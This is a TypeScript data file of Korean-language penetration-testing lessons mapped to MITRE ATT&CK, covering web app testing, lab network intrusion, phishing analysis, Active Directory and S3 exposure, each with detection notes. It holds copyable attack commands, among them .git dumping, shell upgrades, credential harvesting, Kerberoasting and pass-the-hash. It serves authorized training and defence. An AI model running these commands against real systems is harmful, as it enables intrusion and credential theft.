// Pentest learning scenarios with MITRE ATT&CK mapping.
// All for authorized testing / lab environments only.

export type ScenarioCategory = "web" | "network" | "social" | "ad" | "cloud" | "ir";
export type ScenarioRisk = "low" | "med" | "high";

export interface ScenarioStep {
  /** ATT&CK tactic name (Korean + English) */
  tactic: string;
  /** Optional ATT&CK technique IDs (e.g. ["T1595", "T1190"]) */
  technique?: string[];
  /** Step title */
  title: string;
  /** Step body (can be multi-line) */
  body: string;
  /** Suggested lab tab id to jump to (must match LabTool ids) */
  toolJump?: "nmap" | "subdomain" | "sqli" | "msf" | "dirbrute" | "revshell" | "hydra" | "payloads" | "xss" | "ssti" | "traversal";
  /** Suggested commands or payloads (rendered as copyable code) */
  commands?: string[];
}

export interface Scenario {
  id: string;
  category: ScenarioCategory;
  title: string;
  summary: string;
  /** Required environment / authorization */
  prereq: string;
  risk: ScenarioRisk;
  /** ATT&CK tactic IDs covered */
  tactics: string[];
  steps: ScenarioStep[];
  /** Detection / blue-team notes */
  detection?: string[];
  references?: { label: string; url: string }[];
}

export const SCENARIOS: Scenario[] = [
  // ─────────────────────────────────────────────────────────────────
  {
    id: "owasp-web",
    category: "web",
    title: "OWASP Top 10 웹앱 진단",
    summary: "외부 노출 웹 애플리케이션을 OWASP Top 10 (2021) 기준으로 점검하는 표준 흐름.",
    prereq: "대상 웹앱에 대한 명시적 진단 권한 / 범위 합의서.",
    risk: "med",
    tactics: ["TA0043 정찰", "TA0001 초기 침투", "TA0007 발견"],
    steps: [
      {
        tactic: "정찰 (Recon)",
        technique: ["T1595", "T1592"],
        title: "1. 자산 식별 — 서브도메인 + 포트 + 기술 스택",
        body: "Certificate Transparency 로그로 서브도메인 수집 후, 응답 헤더와 페이지 구조로 사용 기술/프레임워크 식별.",
        toolJump: "subdomain",
        commands: [
          "# 패시브 (이 페이지의 서브도메인 정찰 탭)",
          "# 능동 (별도 환경)",
          "subfinder -d target.com -all -recursive | httpx -title -tech-detect",
        ],
      },
      {
        tactic: "발견 (Discovery)",
        technique: ["T1083"],
        title: "2. 디렉토리/파일 브루트포스",
        body: "백업 파일(.bak, .old, .git/), 관리자 페이지, API 엔드포인트 노출 여부 확인.",
        toolJump: "dirbrute",
        commands: [
          "ffuf -u https://target.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -mc 200,301,302,403",
          "gobuster dir -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,bak,old,zip",
        ],
      },
      {
        tactic: "초기 침투 (Initial Access)",
        technique: ["T1190"],
        title: "3. A03:2021 인젝션 — SQLi 검증",
        body: "파라미터에 ' or 1=1-- 같은 단순 페이로드부터 시작해 sqlmap으로 자동화. 위험 옵션(--dump, --os-shell)은 합의된 범위에서만.",
        toolJump: "sqli",
      },
      {
        tactic: "초기 침투 (Initial Access)",
        technique: ["T1059.007"],
        title: "4. A03:2021 인젝션 — XSS 검증",
        body: "사용자 입력이 반사되는 위치(검색, 댓글, 프로필)를 식별 후 컨텍스트별 페이로드 시도. CSP/HttpOnly 적용 여부도 함께 확인.",
        toolJump: "xss",
      },
      {
        tactic: "초기 침투 (Initial Access)",
        technique: ["T1190"],
        title: "5. A05:2021 보안 구성 오류 — 노출된 .git/ .env",
        body: "디렉토리 브포에서 .git/ HEAD 노출 시 git-dumper 또는 wget --mirror로 소스 복원.",
        commands: [
          "curl -s https://target.com/.git/HEAD",
          "git-dumper https://target.com/.git/ ./loot",
          "wget --mirror -np https://target.com/.git/",
        ],
      },
      {
        tactic: "초기 침투 (Initial Access)",
        technique: ["T1190"],
        title: "6. A03:2021 인젝션 — 서버사이드 템플릿 (SSTI)",
        body: "오류 페이지나 사용자 프로필 같은 곳에 {{7*7}} / <%= 7*7 %> 입력 후 49 반환 시 엔진 식별 → 점진적 RCE 시도.",
        toolJump: "ssti",
      },
      {
        tactic: "발견",
        technique: ["T1083"],
        title: "7. A01:2021 접근 통제 결함 — IDOR / Path Traversal",
        body: "파일 다운로드/업로드 파라미터, ?id= 같은 객체 참조에 traversal 또는 다른 사용자 ID 시도.",
        toolJump: "traversal",
      },
    ],
    detection: [
      "WAF (ModSecurity OWASP CRS) 또는 CDN 룰셋이 핵심 페이로드를 차단하는지 검증.",
      "접근 로그에 ../, %2e%2e, UNION SELECT, <script> 패턴이 남는지 SIEM 룰 점검.",
      "5xx 에러율 급증, 단일 IP의 비정상 경로 다양성을 알람.",
    ],
    references: [
      { label: "OWASP Top 10 (2021)", url: "https://owasp.org/Top10/" },
      { label: "PortSwigger Web Security Academy", url: "https://portswigger.net/web-security" },
    ],
  },

  // ─────────────────────────────────────────────────────────────────
  {
    id: "internal-recon",
    category: "network",
    title: "내부망 침투 시뮬레이션 (가상 환경)",
    summary: "허가된 내부 세그먼트에서 호스트 디스커버리부터 첫 셸 획득까지의 표준 흐름.",
    prereq: "격리된 랩 환경(HackTheBox / TryHackMe / 자체 가상망). 운영망 금지.",
    risk: "high",
    tactics: ["TA0043 정찰", "TA0001 초기 침투", "TA0008 측면 이동"],
    steps: [
      {
        tactic: "정찰",
        technique: ["T1018"],
        title: "1. 호스트 디스커버리",
        body: "라우팅 가능한 대역 식별 후 ICMP 또는 ARP 스윕.",
        toolJump: "nmap",
        commands: [
          "nmap -sn 10.10.10.0/24",
          "arp-scan -l",
          "fping -a -g 10.10.10.0/24 2>/dev/null",
        ],
      },
      {
        tactic: "정찰",
        technique: ["T1046"],
        title: "2. 포트/서비스 식별",
        body: "전체 포트 SYN 스캔 후 발견된 포트만 -sV/-sC로 심층 식별.",
        toolJump: "nmap",
        commands: [
          "nmap -p- -T4 --min-rate 1000 -oA tcp_full 10.10.10.5",
          "nmap -p$(cat tcp_full.gnmap | grep open | tr ',' '\\n' | grep -oP '\\d+(?=/open)' | sort -u | paste -sd,) -sV -sC -oA tcp_deep 10.10.10.5",
        ],
      },
      {
        tactic: "초기 침투",
        technique: ["T1190", "T1078"],
        title: "3. 약한 자격증명 점검 (SSH/SMB/RDP)",
        body: "권한 있는 환경에서만. 잠금 정책 확인 후 Hydra로 제한적 시도.",
        toolJump: "hydra",
      },
      {
        tactic: "초기 침투",
        technique: ["T1203"],
        title: "4. 알려진 익스플로잇 — Metasploit",
        body: "버전 식별 후 매칭되는 모듈 검색. exploit/multi/handler로 페이로드 수신 준비.",
        toolJump: "msf",
      },
      {
        tactic: "측면 이동",
        technique: ["T1021"],
        title: "5. 셸 안정화 + 자격증명 수집",
        body: "초기 셸 획득 후 TTY 업그레이드, 호스트 내 .bash_history / 설정파일 확인.",
        toolJump: "revshell",
        commands: [
          "# TTY 업그레이드 (Linux)",
          "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
          "# Ctrl+Z → stty raw -echo; fg → reset",
          "# 자격증명 수집 (Linux)",
          "find / -name 'credentials*' 2>/dev/null; cat ~/.bash_history",
        ],
      },
    ],
    detection: [
      "비업무 시간대 다수 호스트 대상 ICMP/ARP 트래픽 알람.",
      "단일 출발지에서 다수 포트 스캔 (Zeek / Suricata 룰).",
      "비정상 SMB/RDP 인증 실패 누적.",
    ],
    references: [
      { label: "MITRE ATT&CK Enterprise", url: "https://attack.mitre.org/matrices/enterprise/" },
      { label: "HackTricks", url: "https://book.hacktricks.xyz/" },
    ],
  },

  // ─────────────────────────────────────────────────────────────────
  {
    id: "phishing-analysis",
    category: "ir",
    title: "피싱 메일 분석 (Blue Team)",
    summary: "수신된 의심 메일을 정적/동적으로 분석하여 IOC를 추출하고 차단 룰을 생성.",
    prereq: "샘플 메일 .eml 파일. 격리된 분석 VM 권장.",
    risk: "low",
    tactics: ["TA0043 정찰 (방어)", "TA0006 자격증명 접근 (대상)"],
    steps: [
      {
        tactic: "헤더 분석",
        title: "1. SPF/DKIM/DMARC 검증",
        body: "Authentication-Results 헤더, Received 체인, Reply-To와 From 불일치 여부 확인.",
        commands: [
          "# 메일 원문에서 헤더만 추출",
          "grep -i '^Authentication-Results\\|^Received\\|^From\\|^Reply-To\\|^Return-Path' suspicious.eml",
        ],
      },
      {
        tactic: "본문 IOC 추출",
        title: "2. URL/도메인/해시 자동 추출",
        body: "이 OS의 파일 분석 기능으로 .eml 또는 본문 텍스트를 업로드하면 한 번에 IOC가 추출됩니다.",
        commands: ["# 메인 콘솔에서 .eml 드래그&드롭 → 자동 분석"],
      },
      {
        tactic: "URL 평판",
        title: "3. URL 평판 / 스크린샷",
        body: "추출된 URL은 보안 도구의 URL 스캔 탭과 ZEZE1의 IOC 등록을 활용.",
        commands: [
          "# urlscan.io",
          "curl -s 'https://urlscan.io/api/v1/search/?q=domain:phishing-domain.tld' -H 'API-Key: <KEY>'",
        ],
      },
      {
        tactic: "첨부 분석",
        title: "4. 첨부파일 정적 분석",
        body: "악성 매크로 포함 .doc/.xls 또는 .lnk/.iso 컨테이너 여부.",
        commands: [
          "# 오피스 매크로",
          "olevba suspicious.docm",
          "# PE 정보",
          "exiftool sample.exe; pecheck sample.exe",
        ],
      },
      {
        tactic: "차단/대응",
        title: "5. 메일 게이트웨이 차단 + 사용자 통보",
        body: "추출된 IOC를 메일 게이트웨이/방화벽/DNS 싱크홀에 적용. 영향 받은 사용자에게 비밀번호 재설정 안내.",
      },
    ],
    detection: [
      "메일 게이트웨이에서 신생 도메인 (< 30일) 자동 격리 룰.",
      "프록시 로그에서 lookalike 도메인 알람 (Punycode 정규화 후 levenshtein).",
    ],
  },

  // ─────────────────────────────────────────────────────────────────
  {
    id: "ad-recon",
    category: "ad",
    title: "Active Directory 사전 점검",
    summary: "도메인 가입 후 권한 상승 경로 식별 (BloodHound 기반). 합법 권한 + 동의 필수.",
    prereq: "도메인 사용자 권한 + 명시적 점검 동의서. 운영망에서는 반드시 변경 관리 절차 준수.",
    risk: "high",
    tactics: ["TA0007 발견", "TA0006 자격증명 접근", "TA0008 측면 이동"],
    steps: [
      {
        tactic: "발견",
        technique: ["T1087.002"],
        title: "1. 도메인 정보 수집",
        body: "도메인 사용자/그룹/컴퓨터/GPO/신뢰관계 매핑.",
        commands: [
          "# Linux (impacket)",
          "GetADUsers.py -all -dc-ip <DC_IP> domain/user:pass",
          "# Windows (PowerShell)",
          "Get-ADUser -Filter * -Properties *; Get-ADGroup -Filter *",
          "# BloodHound 데이터 수집",
          "bloodhound-python -u user -p pass -d domain.local -ns <DC_IP> -c All",
        ],
      },
      {
        tactic: "자격증명 접근",
        technique: ["T1558.003"],
        title: "2. Kerberoasting",
        body: "SPN 등록된 서비스 계정의 TGS 요청 후 오프라인 크랙. 약한 패스워드의 서비스 계정이 노출됨.",
        commands: [
          "GetUserSPNs.py -request domain/user:pass -dc-ip <DC_IP>",
          "hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt",
        ],
      },
      {
        tactic: "자격증명 접근",
        technique: ["T1558.004"],
        title: "3. AS-REP Roasting",
        body: "사전 인증 비활성화된 계정의 AS-REP 받아 오프라인 크랙.",
        commands: [
          "GetNPUsers.py domain/ -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile asrep.txt",
        ],
      },
      {
        tactic: "측면 이동",
        technique: ["T1021.002"],
        title: "4. SMB 패스-더-해시 / 패스-더-티켓",
        body: "획득한 NT 해시로 다른 호스트 인증 시도. BloodHound 그래프의 \"Shortest path to Domain Admin\" 활용.",
        commands: [
          "crackmapexec smb 10.10.10.0/24 -u admin -H <NT_HASH> --shares",
          "psexec.py domain/admin@10.10.10.5 -hashes :<NT_HASH>",
        ],
      },
    ],
    detection: [
      "이벤트 ID 4769 (TGS 요청) 다량 발생 → Kerberoasting 의심.",
      "이벤트 ID 4768 (TGT 요청) 중 RC4 (etype 0x17) → AS-REP Roasting 의심.",
      "비대화형 로그온 (4624 type 3) 폭증 → 측면 이동 의심.",
    ],
    references: [
      { label: "BloodHound", url: "https://bloodhound.specterops.io/" },
      { label: "Active Directory Security", url: "https://adsecurity.org/" },
    ],
  },

  // ─────────────────────────────────────────────────────────────────
  {
    id: "cloud-s3",
    category: "cloud",
    title: "S3 버킷 노출 점검 (BugBounty)",
    summary: "공개된 S3 버킷에 의해 발생하는 데이터 유출/오픈 디렉토리 점검.",
    prereq: "BugBounty 프로그램 범위 또는 자체 자산.",
    risk: "low",
    tactics: ["TA0043 정찰", "TA0009 수집"],
    steps: [
      {
        tactic: "버킷 이름 추측",
        title: "1. 후보 버킷명 생성",
        body: "조직명, 도메인, dev/staging/backup/logs/assets 같은 접미어 조합.",
        commands: [
          "# 후보 생성 + 검증 한 번에 (s3scanner)",
          "s3scanner scan --bucket-file buckets.txt",
          "# 또는",
          "for s in dev staging backup logs assets media uploads; do",
          "  curl -s -o /dev/null -w '%{http_code} https://target-$s.s3.amazonaws.com\\n' https://target-$s.s3.amazonaws.com",
          "done",
        ],
      },
      {
        tactic: "공개 객체 나열",
        title: "2. 리스팅 가능 여부",
        body: "ListBucket 권한이 익명에게 부여된 경우 XML 응답이 반환됨.",
        commands: [
          "curl -s 'https://target.s3.amazonaws.com/?list-type=2&max-keys=1000' | xmllint --format -",
          "aws s3 ls s3://target/ --no-sign-request",
        ],
      },
      {
        tactic: "ACL/정책 점검",
        title: "3. 객체 ACL / 버킷 정책",
        body: "비인가 ReadObject / WriteObject / WriteAcl 권한 여부.",
        commands: [
          "aws s3api get-bucket-acl --bucket target --no-sign-request",
          "aws s3api get-bucket-policy --bucket target --no-sign-request",
        ],
      },
    ],
    detection: [
      "CloudTrail로 ListBucket / GetObject 익명 호출 알람.",
      "Macie로 PII가 포함된 객체 탐지.",
    ],
    references: [
      { label: "AWS S3 보안 가이드", url: "https://docs.aws.amazon.com/AmazonS3/latest/userguide/security.html" },
    ],
  },
];

export const CATEGORY_LABEL: Record<ScenarioCategory, string> = {
  web: "웹 애플리케이션",
  network: "네트워크 / 시스템",
  social: "소셜 엔지니어링",
  ad: "Active Directory",
  cloud: "클라우드",
  ir: "사고 대응 (Blue)",
};

export const RISK_LABEL: Record<ScenarioRisk, { label: string; color: string }> = {
  low: { label: "낮음", color: "text-emerald-400 border-emerald-500/40" },
  med: { label: "중간", color: "text-amber-400 border-amber-500/40" },
  high: { label: "높음", color: "text-red-400 border-red-500/40" },
};
